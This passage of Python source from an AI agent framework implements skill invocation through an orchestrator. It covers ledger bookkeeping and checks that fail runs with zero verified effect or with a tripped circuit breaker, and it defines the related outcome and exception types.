                raise ValueError("A skill effort override requires an Orchestrator")
            effort_model = self._orchestrator.resolve_model_for_agent(
                agent_name, model_override=model, skill=skill_name, prefer_local=prefer_local,
            ) or ""
            model = effort_model  # freeze the model that the override was validated against

        _args = dict(args or {})
        task = task_override or _build_skill_task(skill_name, _args)

        # Inherit the outer scope if one already exists (e.g. chat turn
        # that called this via a tool), otherwise start a fresh
        # skill-<name> chain so the /decisions timeline shows it as a
        # first-class causal chain.
        _existing_id = current_correlation_id()
        _corr_ctx = correlation_scope(
            _existing_id or new_correlation_id(f"skill-{skill_name}"),
        )

        # Track whether we've persisted a successful outcome already —
        # `_outcome_persisted=True` means the success path has already
        # written to the ledger and we should NOT re-persist in the
        # finally block (that would overwrite with a failure outcome on
        # the SkillZeroEffect re-raise path).
        _outcome_persisted = False

        # When the caller asked for ``prefer_local=True``, push it into
        # the contextvar so EVERY nested dispatch (orchestrator, child
        # subagents called via ``delegate_to_subagent``) inherits the
        # routing preference automatically. Without this, only the
        # top-level dispatch goes local — sub-dispatches like
        # news-curator → fact-checker would still route to cloud.
        with skill_cost_scope(skill_name), skill_effort_scope(effort_model, effort), _corr_ctx, mutation_scope() as counter:
            _prefer_local_token = set_prefer_local(prefer_local) if prefer_local else None
            # ─── Evolution prolog ────────────────────────────────
            # Build a RunManifest and pick a policy only for the
            # OUTERMOST invoke_skill call in the chain. Nested calls
            # inherit the parent's run_id/policy_id from the contextvars
            # that the outer invoke set — persisting a separate run row
            # for every nested call would double-count both runs AND
            # mutations in the outcome layer.
            import time as _time
            _started_perf = _time.perf_counter()
            _parent_run_id = current_run_id()
            _is_outermost = not _parent_run_id
            _manifest = None
            _policy_choice = None
            _run_id_token = None
            _policy_id_token = None

            if _is_outermost:
                try:
                    from agntspace.evolution.manifest import build_run_manifest
                    from agntspace.evolution.selector import select_policy
                    _policy_choice = await select_policy(
                        skill_name,
                        caller=caller,
                        trigger_type=skill_name,
                        parent_run_id="",
                        ledger=(
                            getattr(self._evolution, "ledger", None)
                            if self._evolution is not None else None
                        ),
                        config=(
                            getattr(self._evolution, "config", None)
                            if self._evolution is not None else None
                        ),
                    )
                    _manifest = build_run_manifest(
                        skill_name=skill_name,
                        agent_name=agent_name,
                        caller=caller,
                        correlation_id=current_correlation_id(),
                        policy_id=_policy_choice.policy_id,
                        model_name=getattr(
                            getattr(self, "_llm", None), "model_name", "",
                        ) or "",
                        model_tier=(
                            # Subagent's declared model_tier (capable | fast | reasoning)
                            self._orchestrator.agents.get(agent_name).model_tier
                            if (
                                self._orchestrator is not None
                                and hasattr(self._orchestrator, "agents")
                                and agent_name in self._orchestrator.agents
                            )
                            else ""
                        ),
                        vault_reader=getattr(self, "_vault", None),
                        graph=getattr(self, "_graph", None),
                        registry=getattr(self, "_registry", None),
                    )
                    _run_id_token = set_run_id(_manifest.run_id)
                    _policy_id_token = set_policy_id(_manifest.policy_id)
                    # Persist the manifest up front so a dispatch crash
                    # still leaves a ledger row behind for the epilog
                    # to attach an outcome to.
                    if self._evolution is not None:
                        try:
                            await self._evolution.persist_run(_manifest)
                            await self._evolution.persist_selector_telemetry(
                                run_id=_manifest.run_id,
                                policy_id=_policy_choice.policy_id,
                                eligible_ids=[_policy_choice.policy_id],
                                top_samples=[{
                                    "reflex_id": _policy_choice.policy_id,
                                    "sampled_score": _policy_choice.sampled_score,
                                    "posterior_mean": 0.0,
                                }],
                                chosen_reason=_policy_choice.rationale,
                            )
                        except Exception:
                            log.debug("evolution persist_run failed", exc_info=True)
                except Exception:
                    # Evolution must never break the agent loop. Fall
                    # through to the pre-evolution behavior on any error.
                    log.debug("evolution prolog failed", exc_info=True)
                    _manifest = None
                    _policy_choice = None

            try:
                # ─── Log the intent ─────────────────────────────
                # Inside the scope so the event inherits the
                # correlation id — the /decisions chain view needs
                # every event in one batch to share one id.
                self._log_activity(
                    "skill", "skill_invoked",
                    f"Invoked skill {skill_name} via {agent_name} (caller={caller})",
                    {"skill": skill_name, "agent": agent_name, "caller": caller, "args": _args},
                    importance="low",
                )
                # Dispatch through the orchestrator so contract gating,
                # tool filtering, and the decision log all fire.
                if self._orchestrator is None:
                    raise ValueError(
                        "Agent.invoke_skill requires an Orchestrator — "
                        "this is a programming bug, main.py should wire it",
                    )
                try:
                    # Pass prefer_local through when the orchestrator's
                    # dispatch supports it. Defensive: older orchestrators
                    # without the kwarg fall through to default routing.
                    _dispatch_kwargs = {
                        "agent_name": agent_name,
                        "task": task,
                        "context": (
                            f"You were invoked by {caller} to run the "
                            f"'{skill_name}' skill. Call real tools to do the "
                            f"work. Do not claim success without tool calls."
                        ),
                        "skill_scope": skill_name,
                    }
                    if prefer_local:
                        _dispatch_kwargs["prefer_local"] = True
                    if model and model.strip():
                        _dispatch_kwargs["model_override"] = model.strip()
                    try:
                        result = await self._orchestrator.dispatch(**_dispatch_kwargs)
                    except TypeError:
                        # Orchestrator doesn't accept prefer_local — degrade
                        # gracefully without it.
                        _dispatch_kwargs.pop("prefer_local", None)
                        result = await self._orchestrator.dispatch(**_dispatch_kwargs)
                except Exception as exc:
                    outcome = SkillOutcome(
                        skill=skill_name,
                        agent=agent_name,
                        caller=caller,
                        correlation_id=current_correlation_id(),
                        succeeded=False,
                        mutations=counter.summary(),
                        content="",
                        error=f"{type(exc).__name__}: {exc}",
                        run_id=_manifest.run_id if _manifest else "",
                    )
                    self._log_activity(
                        "skill", "skill_dispatch_failed",
                        f"Skill {skill_name} dispatch raised {type(exc).__name__}",
                        {"skill": skill_name, "agent": agent_name, "error": str(exc)[:500]},
                        importance="high",
                    )
                    if self._decisions is not None:
                        try:
                            await self._decisions.record(
                                actor=agent_name,
                                action_type="skill_invoke",
                                action_target=skill_name,
                                contract_result="failed",
                                triggered_by=caller,
                                rationale=f"Dispatch raised: {type(exc).__name__}",
                                details={"skill": skill_name, "error": str(exc)[:500], **outcome.mutations},
                                error_type=str(getattr(exc, "error_type", "") or ""),
                            )
                        except Exception:
                            log.debug("decision record failed", exc_info=True)
                    raise
                # A dispatched run is a use of the skill, like a chat-turn
                # activation. The recorder's docstring always said so, but
                # only the chat path called it, so the watcher's ingests,
                # routines and the Run button never counted (2026-10-28,
                # found reading the skills deck). Bookkeeping, not an effect.
                self._record_skill_use(skill_name)
                # Dispatch returned — verify the mutation counter moved.
                # A dispatch that said "done!" with zero effect is the
                # exact failure mode that pre-invoke_skill silently
                # tolerated.
                mutations = counter.summary()
                zero_effect = counter.is_zero_effect()
                # A run the tool loop STOPPED (circuit breaker) did not do
                # its work, even when an earlier call in it did something.
                aborted = getattr(result, "stop_reason", "") == "circuit_broken"
                abort_reason = str(getattr(result, "stop_detail", "") or "")
                succeeded = not zero_effect and not aborted
                outcome = SkillOutcome(
                    skill=skill_name,
                    agent=agent_name,
                    caller=caller,
                    correlation_id=current_correlation_id(),
                    succeeded=succeeded,
                    mutations=mutations,
                    content=getattr(result, "content", "") or "",
                    model=getattr(result, "model", "") or "",
                    error=(
                        None if succeeded
                        else "subagent_circuit_broken" if aborted
                        else "skill_zero_effect"
                    ),
                    run_id=_manifest.run_id if _manifest else "",
                )

                # IMPORTANT: log + decision stay inside the correlation
                # scope so their correlation_id is inherited automatically.
                if outcome.succeeded:
                    self._log_activity(
                        "skill", "skill_completed",
                        f"{skill_name} completed via {agent_name}: {mutations}",
                        {"skill": skill_name, "agent": agent_name, **mutations},
                        importance="medium",
                    )
                elif aborted:
                    self._log_activity(
                        "skill", "skill_aborted",
                        f"{skill_name} via {agent_name} was stopped before it finished — re-queue",
                        {"skill": skill_name, "agent": agent_name, **mutations, "reason": abort_reason[:500]},
                        importance="high",
                    )
                else:
                    self._log_activity(
                        "skill", "skill_zero_effect",
                        f"{skill_name} via {agent_name} produced no real mutations — re-queue",
                        {"skill": skill_name, "agent": agent_name, **mutations, "content": outcome.content[:500]},
                        importance="high",
                    )
                if self._decisions is not None:
                    try:
                        await self._decisions.record(
                            actor=agent_name,
                            action_type="skill_invoke",
                            action_target=skill_name,
                            contract_action="delegate_task",
                            contract_result=(
                                "allowed" if outcome.succeeded
                                else "failed" if aborted
                                else "zero_effect"
                            ),
                            triggered_by=caller,
                            context_skills=[skill_name],
                            rationale=(
                                abort_reason if aborted else
                                f"Skill {skill_name} produced {mutations['vault_writes']} writes, "
                                f"{mutations['tool_calls']} tools, {mutations['graph_triples']} triples"
                            ),
                            details={
                                "skill": skill_name,
                                "agent": agent_name,
                                "caller": caller,
                                "args": _args,
                                "mutations": mutations,
                                "succeeded": outcome.succeeded,
                                **({"aborted": True, "reason": abort_reason[:500]} if aborted else {}),
                            },
                            error_type="subagent_circuit_broken" if aborted else "",
                        )
                    except Exception:
                        log.debug("decision record failed for skill_invoke", exc_info=True)

                # ─── Evolution epilog (success + zero-effect) ──
                # Persist outcome BEFORE the SkillZeroEffect re-raise
                # so we have a ledger entry even when the caller's
                # except block handles the exception.
                if _is_outermost and _manifest is not None and self._evolution is not None:
                    try:
                        _duration_ms = int((_time.perf_counter() - _started_perf) * 1000)
                        await self._evolution.persist_outcome_for_run(
                            manifest=_manifest,
                            succeeded=outcome.succeeded,
                            zero_effect=zero_effect,
                            blocked=False,
                            error=outcome.error,
                            duration_ms=_duration_ms,
                            correlation_id=current_correlation_id(),
                        )
                        _outcome_persisted = True
                    except Exception:
                        log.debug("evolution persist_outcome (success path) failed", exc_info=True)
            finally:
                # ─── Evolution epilog (fallback for error path) ──
                # Persist an outcome if the success path never ran
                # (dispatch raised). Reset the contextvars either way
                # so a nested scope's parent doesn't inherit our run_id.
                if _is_outermost and _manifest is not None:
                    if self._evolution is not None and not _outcome_persisted:
                        try:
                            _duration_ms = int((_time.perf_counter() - _started_perf) * 1000)
                            await self._evolution.persist_outcome_for_run(
                                manifest=_manifest,
                                succeeded=False,
                                zero_effect=counter.is_zero_effect(),
                                blocked=False,
                                error="dispatch_raised",
                                duration_ms=_duration_ms,
                                correlation_id=current_correlation_id(),
                            )
                        except Exception:
                            log.debug("evolution persist_outcome (error path) failed", exc_info=True)
                    if _run_id_token is not None:
                        reset_run_id(_run_id_token)
                    if _policy_id_token is not None:
                        reset_policy_id(_policy_id_token)

        # Always reset prefer_local on exit so the contextvar doesn't
        # leak into the caller's scope (e.g. a chat-tool turn that
        # invoked this skill should not have its own subsequent
        # dispatches forced local).
        if _prefer_local_token is not None:
            reset_prefer_local(_prefer_local_token)

        if not outcome.succeeded:
            if aborted:
                raise SkillAborted(
                    skill=skill_name,
                    agent=agent_name,
                    caller=caller,
                    mutations=mutations,
                    content=outcome.content,
                    reason=abort_reason,
                    model=outcome.model,
                )
            raise SkillZeroEffect(
                skill=skill_name,
                agent=agent_name,
                caller=caller,
                mutations=mutations,
                content=outcome.content,
                model=outcome.model,
            )
        return outcome


# ─────────────────────────────────────────────────────────────────
# Supporting types for Agent.invoke_skill
# ─────────────────────────────────────────────────────────────────

from dataclasses import dataclass, field  # noqa: E402


@dataclass
class SkillOutcome:
    """Structured result from ``Agent.invoke_skill``.

    Callers inspect ``succeeded`` to decide whether to re-queue. The
    ``mutations`` dict gives concrete numbers that action plan items and
    SkillSchool can feed back into the learning loop.

    ``run_id`` links this outcome to the evolution ledger's
    ``evolution_runs`` row (empty string when the evolution layer isn't
    wired). Callers that care about evolution attribution (e.g. the work
    queue retry handlers) can read ``run_id`` to fetch the full
    OutcomeVector + selector telemetry via the ledger.
    """

    skill: str
    agent: str
    caller: str
    correlation_id: str
    succeeded: bool
    mutations: dict = field(default_factory=dict)
    content: str = ""
    error: str | None = None
    run_id: str = ""
    model: str = ""


class SkillZeroEffect(Exception):
    """Raised when ``Agent.invoke_skill`` completed but verified zero
    effect — no vault writes, no tool calls, no graph triples.

    Callers (RawWatcher, heartbeat, cron, webhook handlers) must catch
    this and enqueue retry through the persistent work queue. Do NOT
    fall back to calling the service method directly — that defeats
    the whole point of routing through the agent.
    """

    def __init__(
        self,
        *,
        skill: str,
        agent: str,
        caller: str,
        mutations: dict,
        content: str = "",
        model: str = "",
    ) -> None:
        self.skill = skill
        self.agent = agent
        self.caller = caller
        self.mutations = mutations
        self.content = content
        self.model = model
        super().__init__(
            f"SkillZeroEffect: {skill} via {agent} (caller={caller}) "
            f"produced no verifiable mutations — {mutations}. "
            f"Narrative: {content[:200]!r}",
        )


class SkillAborted(SkillZeroEffect):
    """Raised when the subagent running a skill was STOPPED before it
    finished — today, when the tool loop's circuit breaker fired on failing
    tool calls. The work was not done, so it is not a success even when an
    earlier call in the same run did real work.

    A subclass of ``SkillZeroEffect`` on purpose: every caller that already
    re-queues on it (Rule 17) keeps doing so. ``reason`` is the sentence
    saying why the run stopped; surfaces show it instead of "changed nothing".
    """

    def __init__(
        self,
        *,
        skill: str,
        agent: str,
        caller: str,
        mutations: dict,
        content: str = "",
        reason: str = "",
        model: str = "",
    ) -> None:
        super().__init__(skill=skill, agent=agent, caller=caller, mutations=mutations, content=content, model=model)
        self.reason = reason or "The run was stopped before it finished."
        self.args = (f"SkillAborted: {skill} via {agent} (caller={caller}): {self.reason}",)


def _build_skill_task(skill_name: str, args: dict) -> str:
    """Render a minimal, unambiguous task message for a skill invocation.

    The subagent receives this as the user message. We keep it short,
    machine-parseable, and explicit about what's expected so small
    models have less room to improvise.
    """
    import json as _json

    try:
        args_json = _json.dumps(args, ensure_ascii=False, sort_keys=True)
    except Exception:
        args_json = str(args)
    return (
        f"Run skill `{skill_name}` with the following arguments:\n\n"
        f"{args_json}\n\n"
        "Use the tools you have been granted to do the actual work. "
        "Do not describe what you would do — DO it. Return a short "
        "factual summary of what was accomplished."
    )
